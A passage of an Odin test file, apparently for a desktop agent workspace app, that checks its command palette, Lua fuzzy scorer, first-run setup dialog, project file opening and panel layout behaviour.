		if id == "atlas_learns" do testing.expect(t, why == "set_atlas_learns" && "command" not_in r, "Agent memory is a Mac-only toggle")
		if id == "confirm_pending" do testing.expect(t, why != "" && "command" not_in r, "only the Mac can confirm from the palette")
		if id == "cancel_pending" do testing.expect(t, "token" not_in r["command"].(json.Object), "cancel does not carry a token")
		switch id {
		case "cancel_pending", "browser_find", "text_bigger", "text_smaller", "text_reset", "find_in_file", "goto_line", "toggle_wrap", "diff_head", "markdown_edit", "user_guide", "files_reveal_active", "term_find", "term_prev_prompt", "term_next_prompt":
			testing.expectf(t, why == "", "%s must have a browser action", id)
		case "select_next_occurrence", "select_all_occurrences", "add_cursor_above", "add_cursor_below":
			testing.expect_value(t, why, "Not in the web editor")
		}
		device := bool(r["device"].(json.Boolean) or_else false)
		// Device buffers are not the Mac's live editor/terminal, and local folder
		// pickers are replaced by Settings links. All other shared rows agree.
		skip := device
		switch id {
		case "save_file", "diff_head", "files_reveal_active", "browser_find", "markdown_edit", "claude_account_add", "codex_account_add", "agy_account_add": skip = true
		}
		if why == "" && !skip {
			a := action_by_id(id)
			if a != nil && a.make != nil {
				cmd, enabled := a.make()
				testing.expectf(t, enabled == bool(r["enabled"].(json.Boolean)), "%s native enabled %v", id, enabled)
				// A navigation request also conveys the page/tab to open; never send
				// native settings values or a folder argument to the browser.
				jump := a.pick_folder || strings.has_suffix(id, "_default_flags") || id == "ask_agent" || id == "atlas_tab_chat" || id == "new_chat" || id == "job_new"
				if cmd != nil && enabled && !jump {
					got := string(r["command"].(json.Object)["type"].(json.String))
					testing.expectf(t, core.command_type(cmd) == got, "%s native %s web %s", id, core.command_type(cmd), got)
				}
			}
		}
		if c, ok := r["command"].(json.Object); ok {
			name := string(c["type"].(json.String))
			spec := core.command_spec(name)
			testing.expectf(t, spec != nil && core.web_may_run(name, spec.who) && core.who_allows(.UI, spec.who), "%s: %s permitted", id, name)
			if name == "set_focus" do testing.expectf(t, core.is_widget(string(c["widget"].(json.String))), "%s focus", id)
			if r["enabled"].(json.Boolean) {
				wire, _ := json.marshal(c, {}, context.temp_allocator)
				cmd, e := core.parse_command(string(wire), context.temp_allocator)
				testing.expectf(t, e == "", "%s parses: %s", id, e)
				if d, ok := cmd.(core.Doc_Save); ok && id == "save_file" do save = d.doc_id == 23 && d.rev == 4
			}
		} else if !device {
			testing.expectf(t, why != "" && !r["enabled"].(json.Boolean), "%s explains its platform requirement", id)
			append(&mac, id)
		}
	}
	testing.expect(t, save, "Save targets the focused document revision")
	testing.expect(t, seen["atlas_learns"], "Agent memory is discoverable in the palette")
	fmt.printfln("Web palette: %d rows, %d unavailable: %v", len(seen), len(mac), mac[:])
	for a in ACTIONS do if !a.no_palette do testing.expectf(t, seen[a.id], "%s missing from web palette", a.id)
	// Compare the actual Lua IDE and palette controls against the same projection,
	// both without a symbol source and with one. Neither may advertise a dead picker.
	pkg: uilua.Package
	defer uilua.package_destroy(&pkg)
	if !testing.expect_value(t, uilua.package_read_bundled(&pkg, PROOF_UI_DIR), "") do return
	h: uilua.Host
	uilua.host_init(&h)
	defer uilua.host_destroy(&h)
	delete(h.platform)
	h.platform = strings.clone("web")
	h.view_rev = 1
	for pair in ([][2]string{{"files", `{"left_tab":"files","root":"@abc"}`}, {"docs", `{"items":[{"session":5,"tab":8,"kind":"editor","name":"main.odin","doc":23}]}`}, {"tabs", `{"items":[{"id":8,"kind":"editor"}]}`}, {"status", `{"current_session":5,"active_tab":8,"left_tab":"files","focus_widget":"palette"}`}}) do assert(uilua.host_set_view(&h, pair[0], pair[1]))
	if !testing.expect(t, uilua.host_reload(&h, &pkg)) do return
	tr := &h.profiles[0].tree
	for e in ([][3]string{{"outline", "toggle", ""}, {"query", "change", `{"value":"Go to symbol"}`}}) {
		ok, why := uilua.host_event(&h, 0, proof_id(tr, e[0]), e[1], e[2])
		testing.expect(t, ok, why)
		uilua.host_update(&h)
	}
	for present in ([]bool{false, true}) {
		cp: core.Ui_Control_Plane
		if present do cp.outline = {{name = "entry", line = 1}}
		actions, _ := core.ui_view_json(&core.state, "actions", {web = true}, &cp)
		h.view_rev += 1
		assert(uilua.host_set_view(&h, "actions", actions))
		if present do assert(uilua.host_set_view(&h, "files", `{"left_tab":"files","root":"@abc","outline_symbols":[{"name":"entry","line":1}]}`))
		uilua.host_update(&h)
		for key in ([]string{"goto", "action:goto_symbol"}) {
			i := proof_find(tr, key)
			testing.expectf(t, i != 0 && (.Disabled not_in tr.nodes[i].flags) == present, "%s matches projected symbols (%v)", key, present)
		}
	}
	// Compare rendered palette rows with the controls outside the action table.
	// For settings, Quick Open reads the independent project index, not actions.
	enabled := make(map[string]bool, context.temp_allocator)
	control :: proc(t: ^testing.T, tr: ^uiir.Tree, key: string) -> bool {
		i := proof_find(tr, key)
		testing.expectf(t, i != 0, "missing Lua control %s", key)
		return i != 0 && .Disabled not_in tr.nodes[i].flags
	}
	event :: proc(t: ^testing.T, h: ^uilua.Host, key, event: string, args := "") {
		ok, why := uilua.host_event(h, 0, proof_id(&h.profiles[0].tree, key), event, args)
		testing.expectf(t, ok, "%s: %s", key, why)
		uilua.host_update(h)
	}
	h.view_rev += 1
	ws, _ := core.ui_view_json(&core.state, "workspaces", {web = true})
	assert(uilua.host_set_view(&h, "workspaces", ws))
	assert(uilua.host_set_view(&h, "status", `{"current_session":5,"left_tab":"files","focus_widget":"settings"}`))
	assert(uilua.host_set_view(&h, "files", `{"root":"@abc","visible":[{"path":"@abc/main.odin","name":"main.odin","rel":"main.odin"}]}`))
	uilua.host_update(&h)
	event(t, &h, "section:appearance", "press")
	enabled["edit_ui"] = control(t, tr, "sub:edit_ui")
	testing.expect_value(t, proof_find(tr, "workspace_open"), 0)
	enabled["files_refresh"] = control(t, tr, "refresh")
	event(t, &h, "path:main.odin", "context")
	enabled["files_reveal_finder"] = control(t, tr, "reveal")
	enabled["reveal_file"] = enabled["files_reveal_finder"]
	// Navigation works on the browser; the chooser alone owns the Mac-only browser.
	h.view_rev += 1
	assert(uilua.host_set_view(&h, "status", `{"current_session":5,"left_tab":"files","focus_widget":"picker","focus_target":"open_folder"}`))
	uilua.host_update(&h)
	testing.expect(t, !control(t, tr, "browse"))
	enabled["open_folder"] = control(t, tr, "open:folder")
	for present in ([]bool{false, true}) {
		dir := proof_data_dir(present ? "palette-settings" : "palette-empty")
		defer proof_rm(dir)
		root := core.fs_real(dir)
		// A non-repository walk skips dotfolders. Index the two real files with git.
		_, initialized := core.git_run(root, "init", "-q")
		assert(initialized)
		if present do for folder in ([]string{".pi", ".claude"}) {
			os.make_directory(fmt.tprintf("%s/%s", root, folder))
			_ = os.write_entire_file(fmt.tprintf("%s/%s/settings.json", root, folder), transmute([]u8)string("{}"))
		}
		if present {
			_, indexed := core.git_run(root, "add", "-f", ".pi/settings.json", ".claude/settings.json")
			assert(indexed)
		}
		core.state.projects[0].cwd = root
		for &session in core.state.open_sessions do session.cwd = root
		core.fs_project_files(root)
		h.view_rev += 1
		for selector in ([]string{"status", "files", "actions"}) {
			view, _ := core.ui_view_json(&core.state, selector, {web = true})
			assert(uilua.host_set_view(&h, selector, view))
		}
		uilua.host_update(&h)
		event(t, &h, "query", "change", `{"value":""}`)
		for pair in ([][2]string{{"edit_project_settings", "path:.pi/settings.json"}, {"edit_claude_project_settings", "path:.claude/settings.json"}}) {
			i := proof_find(tr, pair[1])
			enabled[pair[0]] = i != 0 && .Disabled not_in tr.nodes[i].flags
			testing.expectf(t, enabled[pair[0]] == present, "%s indexed when present", pair[1])
		}
		// Search the actual browser command index, not just the curated quick actions.
		for pair in ([][2]string{{"new_session", "new session"}, {"new_chat", "new chat"}, {"new_dry_dock", "dry dock"}, {"add_project", "add project"}, {"open_folder", "open in ide"}}) {
			event(t, &h, "query", "change", fmt.tprintf(`{{"value":%q}}`, pair[1]))
			testing.expectf(t, proof_find(tr, fmt.tprintf("action:%s", pair[0])) != 0, "search: %s", pair[1])
		}
		for pair in ([][2]string{{"edit_ui", "Edit UI"}, {"open_folder", "Open in IDE…"}, {"files_refresh", "Refresh files"}, {"files_reveal_finder", "Reveal in Finder"}, {"reveal_file", "Reveal in Finder"}, {"edit_project_settings", "Edit project pi settings"}, {"edit_claude_project_settings", "Edit project Claude settings"}}) {
			event(t, &h, "query", "change", fmt.tprintf(`{{"value":%q}}`, pair[1]))
			key := fmt.tprintf("action:%s", pair[0])
			testing.expectf(t, control(t, tr, key) == enabled[pair[0]], "%s matches its Lua control", pair[0])
		}
	}
	core.state.focus_widget = "shortcuts"
	keyboard, _ := core.ui_view_json(&core.state, "actions", {web = true})
	for i in 1 ..= 9 {
		testing.expect(t, strings.contains(keyboard, fmt.tprintf(`"shortcut":"⌘%d"`, i)))
		if i <= 6 do testing.expect(t, strings.contains(keyboard, fmt.tprintf(`"shortcut":"⌥⌘%d"`, i)))
	}
	core.state.focus_widget = "palette"
	// Return from Deck never targets a closed session or Home.
	core.state.current_session = 0
	core.state.open_sessions[1].home = true
	for prior in ([]u64{5, 999}) {
		core.state.shown_before = prior
		wire, _ := core.ui_view_json(&core.state, "actions", {web = true})
		rows, _ := json.parse_string(wire, allocator = context.temp_allocator)
		for x in rows.(json.Object)["items"].(json.Array) {
			r := x.(json.Object)
			if r["id"].(json.String) == "deck_view" do testing.expect_value(t, int(r["command"].(json.Object)["session"].(json.Float)), 4)
		}
	}
}

// Exercise the actual bundled Lua scorer against the native reference over a small
// alphabet with a word separator. Include no hits, prefix and scattered matches.
@(test)
palette_score_twin :: proc(t: ^testing.T) {
	vm, err := lua.ui_vm_create({})
	if !testing.expect(t, err == "", err) do return
	defer lua.ui_vm_destroy(vm)
	src := #load("../ui/deckhand/components/palette.lua", string)
	if !testing.expect_value(t, lua.ui_vm_load(vm, "palette", src, "deckhand", "palette.lua", context.temp_allocator), "") do return
	for old in ([]string{`{"recent":""}`, `{"recent":"action:settings"}`}) {
		testing.expect_value(t, lua.ui_vm_state_init(vm, "palette", "test", old, 1, context.temp_allocator), "")
		saved, _, ok := lua.ui_vm_state_export(vm, "palette", "test", context.temp_allocator)
		testing.expectf(t, ok && !strings.contains(saved, `[""]`) && strings.contains(saved, "action:settings") == strings.contains(old, "action:settings"), "migrated %s: %s", old, saved)
	}
	b := strings.builder_make(context.temp_allocator)
	strings.write_string(&b, src[:strings.index(src, "local KIND =")])
	strings.write_string(&b, "return {\n")
	n := 0
	want := make([dynamic]int, context.temp_allocator)
	chars, mixed := "ab-", "aB-"
	for i in 0 ..< 81 {
		text := fmt.tprintf("%c%c%c%c", chars[i%3], mixed[i/3%3], chars[i/9%3], chars[i/27])
		for w in ([]string{"a", "b", "ab", "ba", "ab-", "aba"}) {
			score, _, ok := core.fuzzy_score(w, text)
			append(&want, ok ? score : -1)
			fmt.sbprintf(&b, "n%d = score(%q,%q) or -1,\n", n, w, text)
			n += 1
		}
	}
	strings.write_string(&b, "}")
	why := lua.ui_vm_load(vm, "scores", strings.to_string(b), "deckhand", "palette.lua", context.temp_allocator)
	if !testing.expect(t, why == "", why) do return
	for expected, i in want {
		got, ok := lua.ui_vm_module_int(vm, "scores", fmt.tprintf("n%d", i))
		testing.expectf(t, ok && got == i64(expected), "case %d: %d, want %d", i, got, expected)
	}
}

// R1 (UX P0): ⌘K offers every action of the window's table but the no_palette ones, by its
// title (deck.view.actions while the palette has the focus), greyed when it does not apply, and a
// row run closes the palette and runs the window action (a native dispatch: action_run).
@(test)
w14_r1_palette_offers_every_action :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("w14r1pal")
	defer proof_rm(dir)
	s := proof_state()
	saved_open, saved_cur := state.open_sessions, state.current_session
	defer state.open_sessions, state.current_session = saved_open, saved_cur
	state.open_sessions, state.current_session = s.open_sessions, 5
	old_run := ui_bridge_action_run
	ui_bridge_action_run = proof_action_record
	defer ui_bridge_action_run = old_run
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	{
		s.focus_widget = "palette"
		samples: [11]f64
		for &us in samples {
			start := time.tick_now()
			ui_bridge_actions_json(&s)
			us = time.duration_microseconds(time.tick_since(start))
		}
		slice.sort(samples[:])
		fmt.printfln("palette actions, session open, 11 samples: median %.0f us, max %.0f us", samples[5], samples[10])
		for &us in samples {
			proof_focus(t, &b, &s, "")
			start := time.tick_now()
			s.focus_widget = "palette"
			s.version += 1
			ui_bridge_sync_views(&b, &s)
			proof_frame(t, &b, "first paint")
			us = time.duration_microseconds(time.tick_since(start))
			testing.expect(t, proof_find(ui_bridge_tree(&b), "quick:instructions") != 0, "results on the opening frame")
		}
		first := samples[0]
		slice.sort(samples[:])
		fmt.printfln("Quick switch projection + first frame, 11 opens: first %.0f us, median %.0f us, max %.0f us", first, samples[5], samples[10])
		s.focus_widget = ""
	}
	// Only activation needs an actual checkout. Seed its listing outside a frame.
	{
		context.allocator = runtime.heap_allocator()
		s.open_sessions[1].cwd = dir
		core.fs_project_files(core.fs_real(dir))
	}
	tree := proof_focus(t, &b, &s, "palette")
	query := proof_id(tree, "query", proof_find(tree, "deckhand.palette"))
	if !testing.expect(t, query != 0, "the palette's query field") do return
	// A numbered result runs the visible row, not the tab behind Quick switch.
	{
		old := state.focus_widget
		ui_bridge_live, state.focus_widget = &b, "palette"
		defer ui_bridge_live, state.focus_widget = nil, old
		ok, err := uilua.host_event(&b.host, b.cfg.profile, query, "change", `{"value":"warm"}`, 0)
		testing.expect(t, ok, err)
		uilua.host_update(&b.host)
		proof_frame(t, &b, "warm result")
		testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = ._1, modifiers = sapp.MODIFIER_SUPER}))
		testing.expect(t, len(proof_actions_ran) == 1 && proof_actions_ran[0] == "look_warm", "⌘1 runs Quick switch’s first result")
	}
	offered, enabled, run := 0, 0, 0
	for &a in ACTIONS {
		if a.no_palette do continue
		// R2: a human title, never the raw id (look_warm, setup)
		title := action_palette_title(&a)
		testing.expectf(t, title != "" && title != a.id && !strings.contains(title, "_"), "%s: a human title (%q)", a.id, title)
		ok, err := uilua.host_event(&b.host, b.cfg.profile, query, "change", fmt.tprintf(`{{"value":%q}}`, title), 0)
		if !testing.expectf(t, ok, "%s: the query: %s", a.id, err) do continue
		uilua.host_update(&b.host)
		tree = ui_bridge_tree(&b)
		i := proof_find(tree, fmt.tprintf("action:%s", a.id))
		if !testing.expectf(t, i != 0, "%s (%q) is offered", a.id, title) do continue
		if a.id == "files_refresh" {
			args := uiir.str_get(tree, tree.actions[tree.nodes[i].events[.Press]].args_json)
			testing.expect(t, strings.contains(args, core.fs_real(dir)), "the palette binds the checkout it showed")
		}
		offered += 1
		if .Disabled in tree.nodes[i].flags do continue
		enabled += 1
		// run: the palette closes, then the window action runs
		before, runs := len(proof_actions_ran), proof_ran("set_focus")
		ev := UI_Bridge_Event{gen = tree.generation, node = tree.nodes[i].id, event = .Press, provider = "deckhand", trust = .Bundled, route = .Event}
		dok, derr := ui_bridge_dispatch(&b, ev)
		if testing.expectf(t, dok, "%s dispatches: %s", a.id, derr) && len(proof_actions_ran) == before + 1 && proof_actions_ran[before] == a.id && proof_ran("set_focus") == runs + 1 do run += 1
	}
	n := 0
	for a in ACTIONS do if !a.no_palette do n += 1
	testing.expect_value(t, offered, n)
	// an action with no label at all: its id in words, never the id
	bare := Action{id = "reload_all_pi"}
	testing.expect_value(t, action_palette_title(&bare), "Reload all pi")
	testing.expect_value(t, run, enabled)
	testing.expectf(t, enabled > 20, "sometimes: actions that apply now (%d)", enabled)
	testing.expect_value(t, b.counters.effects_refused, 0)
	// and every one is a native action of this window (none refused, enabled now or not)
	for &a in ACTIONS do if !a.no_palette do testing.expectf(t, ui_bridge_native(&b, a.id, nil) == "", "%s: a window action", a.id)
	// the palette closed: its table is not read (make looks at the disk)
	s.focus_widget = ""
	testing.expect_value(t, ui_bridge_actions_json(&s), `{"live":false,"items":[]}`)
}

// R1 (UX P0): a fresh install's Set up Deckhand is deckhand.setup on focus "setup" (no dead
// focus): its folder field takes the keys, Enter finishes (set_home_dir with the sheet's close),
// Skip and Esc close it (setup_sheet{open = false}); the keyboard is never held by a native focus.
@(test)
w14_r1_first_run_setup :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("w14r1setup")
	defer proof_rm(dir)
	s := proof_state()
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	ui_bridge_live = &b
	defer ui_bridge_live = nil
	old_focus := state.focus_widget
	defer state.focus_widget = old_focus
	state.focus_widget = "setup"
	testing.expect(t, !native_widget_focused() && lua_overlay_focused(), "setup is a Lua dialog's focus, never a native one")
	tree := proof_focus(t, &b, &s, "setup")
	// The protected confirmation must take input before the Setup form beneath it.
	approval := uit_index(tree, b.tree_state.top_modal)
	testing.expect(t, approval != 0 && proof_find(tree, "approve:3", approval) != 0, "Setup keeps the pending confirmation in front")
	clear(&s.pending_confirmations)
	tree = proof_focus(t, &b, &s, "setup")
	field := proof_id(tree, "folder", proof_find(tree, "deckhand.setup"))
	if !testing.expect(t, field != 0 && proof_find(tree, "overlay:setup") != 0, "Set up Deckhand's dialog and its folder field") do return
	testing.expect(t, proof_find(tree, "harness:pi") != 0 && proof_find(tree, "harness:claude") != 0, "the agents found are listed")
	// The main folder comes first; Chats, Accounts and Layout are optional, behind More options.
	testing.expect(t, proof_find(tree, "choose_main", proof_find(tree, "deckhand.setup")) != 0, "Setup: choose_main")
	testing.expect(t, proof_find(tree, "steps", proof_find(tree, "deckhand.setup")) == 0, "Setup: optional steps start folded")
	if testing.expect(t, proof_click(&b, proof_id(tree, "options", proof_find(tree, "deckhand.setup"))), "Setup: More options") {
		tree = proof_focus(t, &b, &s, "setup")
		for key in ([]string{"chats", "accounts", "layout"}) {
			testing.expectf(t, proof_find(tree, key, proof_find(tree, "steps")) != 0, "Setup: %s", key)
		}
		testing.expect(t, proof_click(&b, proof_id(tree, "options", proof_find(tree, "deckhand.setup"))), "Setup: Hide options")
		tree = proof_focus(t, &b, &s, "setup")
		field = proof_id(tree, "folder", proof_find(tree, "deckhand.setup"))
	}
	// each by its own name (pi is pi, never Claude Code)
	wj := ui_bridge_window_json(state)
	testing.expectf(t, strings.contains(wj, `{"id":"pi","name":"pi",`) && strings.contains(wj, `{"id":"claude","name":"Claude Code",`), "the agents' names: %s", wj)
	// a click in the field, typed text: the field's
	r, rok := proof_box(&b, field)
	testing.expect(t, rok, "the field is laid out")
	proof_ev(.MOUSE_DOWN, x = r.x + 4, y = r.y + r.w / 2)
	proof_ev(.MOUSE_UP, x = r.x + 4, y = r.y + r.w / 2)
	testing.expect(t, ui_bridge_field_focused(), "the field has the keyboard")
	if f, fok := &b.tree_state.fields[field]; fok do tf_set(&f.field, "") // the folder found, selected and deleted
	for c in "/tmp/notes" do testing.expectf(t, proof_ev(.CHAR, ch = c), "%c is the field's", c)
	text, _, _ := ui_tree_field(&b.tree_state, field)
	testing.expect_value(t, text, "/tmp/notes")
	// Enter: the main folder set with the sheet's close (typed since the last frame: the field's
	// Change now, its Submit with the next frame, as the tree built after the Change has it)
	testing.expect(t, proof_ev(.KEY_DOWN, .ENTER), "Enter is the field's")
	proof_frame(t, &b, "the submit's frame")
	ui_bridge_drain(&b) // (the live window drains after each frame)
	testing.expectf(t, slice.contains(proof_opened[:], "home:/tmp/notes:true"), "Finish set the main folder and closes the sheet (%v, %v)", proof_opened[:], b.host.diags[:])
	for path in ([]string{"pi-desk", "Deckhand"}) {
		os.make_directory(fmt.tprintf("%s/%s", dir, path))
		testing.expect_value(t, setup_create_path(dir), fmt.tprintf("~/%s", path))
	}
	// An invalid main folder must not commit a separate Chats folder.
	before := proof_ran("set_folder")
	bad := make(json.Object, context.temp_allocator)
	bad["path"], bad["chats"] = json.String("relative"), json.String("~/OtherChats")
	testing.expect(t, ui_bridge_native(&b, "setup_done", bad) != "")
	testing.expect_value(t, proof_ran("set_folder"), before)
	bad["path"] = json.String("~/Valid")
	ui_bridge_native(&b, "setup_done", bad)
	testing.expect(t, proof_ran("set_folder") == before, "one atomic Finish command even with a Chats override")
	// Skip: closed, seen
	proof_frame(t, &b, "after finish")
	tree = ui_bridge_tree(&b)
	n := proof_ran("setup_sheet")
	testing.expect(t, proof_activate(&b, proof_id(tree, "skip", proof_find(tree, "deckhand.setup"))), "Skip activates")
	testing.expect_value(t, proof_ran("setup_sheet"), n + 1)
	// Esc in the field: the dialog's close is Skip's (never a bare set_focus that leaves it due again)
	proof_frame(t, &b, "after skip")
	tree = ui_bridge_tree(&b)
	ui_tree_focus(&b.tree_state, proof_id(tree, "folder", proof_find(tree, "deckhand.setup")))
	testing.expect(t, proof_ev(.KEY_DOWN, .ESCAPE), "Esc in the dialog's field is the dialog's")
	testing.expect_value(t, proof_ran("setup_sheet"), n + 2)
	testing.expect_value(t, proof_ran("set_focus"), 0)
}

// R1 (UX P0): the project's files, opened or not: the IDE's Project Files (left tab "files" →
// deckhand.work's IDE mode) and the palette (⌘K, ⌘P) list them; a click or Enter on README.md,
// which no tab has open, opens it (open_file with its path); R2: also next to more nested files
// than the list holds.
@(test)
w14_r1_project_files_open_unopened :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	context.allocator = runtime.heap_allocator() // the file list cache outlives a test (fs_model)
	dir := proof_data_dir("w14r1files")
	defer proof_rm(dir)
	proj := strings.clone(fmt.tprintf("%s/proj", dir), context.temp_allocator)
	os.make_directory(proj)
	os.make_directory(fmt.tprintf("%s/src", proj))
	_ = os.write_entire_file(fmt.tprintf("%s/README.md", proj), transmute([]u8)string("# hi"))
	_ = os.write_entire_file(fmt.tprintf("%s/src/main.odin", proj), transmute([]u8)string("package main"))
	// R2: more nested files than the list holds (folders first and depth first would fill it
	// before the root's README.md)
	os.make_directory(fmt.tprintf("%s/z", proj))
	for i in 0 ..< core.UI_VIEW_FILES_MAX + 20 do _ = os.write_entire_file(fmt.tprintf("%s/z/f%03d.txt", proj, i), transmute([]u8)string("x"))
	// Seed the fixture outside a frame. ui_view_files_entries_local_only exercises the cold worker.
	root := core.fs_real(proj)
	core.fs_project_files(root)
	sync := core.fs_stats.list_runs_sync
	s := proof_state()
	s.projects[0].cwd = proj
	for &os_ in s.open_sessions do os_.cwd = proj
	s.layout.left_tab = .Files
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	tree := ui_bridge_tree(&b)
	readme := fmt.tprintf("%s/README.md", core.fs_real(proj))
	// the IDE: Project Files, nested (src/ first), README.md not open in any tab
	testing.expect(t, proof_find(tree, "ide") != 0, "left tab files: the IDE mode")
	// A snapshot with only the index must also wait for expansion, without losing the file.
	testing.expect(t, proof_find(tree, "path:src/main.odin") == 0, "index fallback starts collapsed")
	testing.expect(t, proof_activate(&b, proof_id(tree, "dir:src")) && proof_ran("files_expand") == 1)
	fr := core.Files_Root{root = root}
	append(&fr.dirs, "src")
	append(&s.files.expanded, fr)
	tree = proof_focus(t, &b, &s, "")
	project := proof_find(tree, "project")
	testing.expect(t, project != 0 && proof_find(tree, "dir:src", project) != 0 && proof_find(tree, "path:src/main.odin", proof_find(tree, "dir:src")) != 0, "Project Files: src/ and its file under it")
	row := proof_id(tree, "path:README.md", project)
	if !testing.expect(t, row != 0, "README.md is listed") do return
	testing.expect(t, proof_activate(&b, row), "README.md activates")
	testing.expectf(t, slice.contains(proof_opened[:], readme), "open_file %s (%v)", readme, proof_opened[:])
	// The palette's real Change dispatch starts a bounded pass, not a synchronous list.
	old_focus, old_request := state.focus_widget, ui_bridge_requested
	defer state.focus_widget, ui_bridge_requested = old_focus, old_request
	state.focus_widget = "palette"
	for file, i in ([]string{"README.md", "z/f519.txt"}) {
		if i == 1 do action_by_id("open_file").prepare()
		clear(&proof_opened)
		tree = proof_focus(t, &b, &s, "palette")
		palette := proof_find(tree, "deckhand.palette")
		if i == 1 do testing.expect(t, proof_find(tree, "quick:instructions", palette) == 0, "⌘P shows files only")
		query := proof_id(tree, "query", palette)
		ok, err := ui_bridge_dispatch(&b, {gen = tree.generation, node = query, event = .Change, value = file, provider = "deckhand", trust = .Bundled, route = .Event})
		testing.expect(t, ok, err)
		for _ in 0 ..< 100 {
			ui_bridge_sync_views(&b, &s)
			if b.quick.done do break
		}
		app.redraw = false
		ui_bridge_sync_views(&b, &s)
		testing.expect(t, !app.redraw, "completed Quick Open is idle")
		proof_frame(t, &b, file)
		tree = ui_bridge_tree(&b)
		testing.expectf(t, b.quick.done && proof_find(tree, fmt.tprintf("path:%s", file), proof_find(tree, "deckhand.palette")) != 0, "palette lists %s (%v)", file, b.host.diags[:])
		testing.expect(t, proof_activate(&b, query), "Enter in the query runs the first row")
		testing.expectf(t, slice.contains(proof_opened[:], fmt.tprintf("%s/%s", root, file)), "opened %s (%v)", file, proof_opened[:])
	}
	cmd, toggled := action_by_id("open_file").make()
	focus, is_focus := cmd.(core.Set_Focus)
	testing.expect(t, toggled && is_focus && focus.widget == "", "⌘P again closes file mode")
	testing.expect_value(t, core.fs_stats.list_runs_sync, sync)
}

// Long session names must elide before the divider. The Bridge's trailing
// controls must stay visible when its split loses width, including on regrowth.
@(test)
bridge_fits_split :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	// Reproduce a child retaining the previous rail's intrinsic width.
	dir := proof_data_dir("bridgefits", {"components/wide.lua", `return ui.component{
		id = "user.wide", slot = "workspace.navigator", order = 40,
		render = function() return ui.row{key = "wide", w = 362, h = 1} end}`})
	defer proof_rm(dir)
	s := proof_state()
	s.layout.left_open, s.layout.right_open = true, true
	s.settings.remote_machines = true
	clear(&s.pending_confirmations)
	s.open_sessions[0].pi_session_id = "saved"
	s.open_sessions[0].tabs[0].agent = .Error
	s.open_sessions[0].title = strings.repeat("very-long-session-name-", 8, context.temp_allocator)
	for i in 2..=27 do append(&s.projects, core.Project{id = u64(i), name = fmt.tprintf("Example long project name %d", i), cwd = fmt.tprintf("/tmp/project-%d", i)})
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	for size in ([][2]int{{1860, 413}, {1400, 306}, {1400, 200}, {1400, 360}, {1200, 300}, {1860, 300}, {1400, 300}}) {
		s.layout.left_width = f32(size.y)
		s.version += 1
		ui_bridge_sync_views(&b, &s)
		for _ in 0..<3 do proof_frame(t, &b, "bridge resize", width = f32(size.x))
		tr := ui_bridge_tree(&b)
		divider := clay.GetElementData(uit_elem(&b.tree_state, proof_find(tr, "rail:left"), .Split))
		if !testing.expect(t, divider.found) do return
		for key in ([]string{"navigator", "open:bell", "hide_rail", "open:fleet", "next", "search", "more", "filters_more", "session:4"}) {
			r, ok := proof_box(&b, proof_id(tr, key, proof_find(tr, "rail:left")))
			testing.expectf(t, ok && r.z > 0 && r.x + r.z <= divider.boundingBox.x + 0.5, "%v: %s %v past divider %v", size, key, r, divider.boundingBox.x)
		}
	}
}

// R1 (UX P1): what the layout says is what shows: ⌘B (left_open) hides the navigator, ⌥⌘B
// (right_open) the inspector; the left tab picks deckhand.work's mode (sessions, files → IDE,
// jobs), and a mode tab clicked sets the left tab (the menus' checkmarks follow).
@(test)
w14_r1_layout_and_left_tab :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("w14r1layout")
	defer proof_rm(dir)
	s := proof_state()
	s.layout.left_open, s.layout.right_open = true, true
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	tree := ui_bridge_tree(&b)
	testing.expect(t, proof_find(tree, "navigator") != 0 && proof_find(tree, "deckhand.inspector") != 0, "both shown")
	for c in ([][2]bool{{false, true}, {true, false}, {false, false}, {true, true}}) {
		s.layout.left_open, s.layout.right_open = c[0], c[1]
		s.version += 1
		ui_bridge_sync_views(&b, &s)
		proof_frame(t, &b, "layout")
		tree = ui_bridge_tree(&b)
		testing.expectf(t, (proof_find(tree, "navigator") != 0) == c[0], "⌘B: the navigator shown %v", c[0])
		testing.expectf(t, (proof_find(tree, "deckhand.inspector") != 0) == c[1], "⌥⌘B: the inspector shown %v", c[1])
	}
	// the left tab is the work mode
	for c in ([]struct {tab: core.Left_Tab, key: string}{{.Jobs, "jobs"}, {.Files, "ide"}, {.Tools, "tools"}, {.Sessions, "strip"}}) {
		s.layout.left_tab = c.tab
		s.version += 1
		ui_bridge_sync_views(&b, &s)
		proof_frame(t, &b, "left tab")
		tree = ui_bridge_tree(&b)
		testing.expectf(t, proof_find(tree, c.key) != 0, "left tab %v shows %s", c.tab, c.key)
		_, placed := surface_rect(7)
		testing.expectf(t, placed == (c.tab == .Sessions), "%v: only Sessions places the terminal", c.tab)
	}
	// a mode tab clicked: the left tab set (set_left_tab), the navigator left as it is (keep_layout)
	testing.expect(t, proof_activate(&b, proof_id(tree, "mode:jobs")), "the Jobs mode tab")
	testing.expectf(t, slice.contains(proof_opened[:], "left_tab:Jobs:keep"), "set_left_tab jobs (%v)", proof_opened[:])
	testing.expect(t, proof_activate(&b, proof_id(tree, "mode:ide")), "the IDE mode tab")
	testing.expectf(t, slice.contains(proof_opened[:], "left_tab:Files:keep"), "set_left_tab files (%v)", proof_opened[:])
	// R2: ⌘B hid the navigator, then a mode tab (IDE, Jobs) clicked: it stays hidden; the menus'
	// View › Jobs (no keep_layout) still shows it
	{
		context.allocator = runtime.heap_allocator() // a command's state outlives the test
		saved_layout := state.layout
		defer state.layout = saved_layout
		state.layout.left_open, state.layout.left_tab = false, .Sessions
		for tab in ([]core.Left_Tab{.Files, .Jobs, .Sessions}) {
			testing.expect(t, core.run_command(core.Set_Left_Tab{tab = tab, keep_layout = true}, {kind = .UI}).ok)
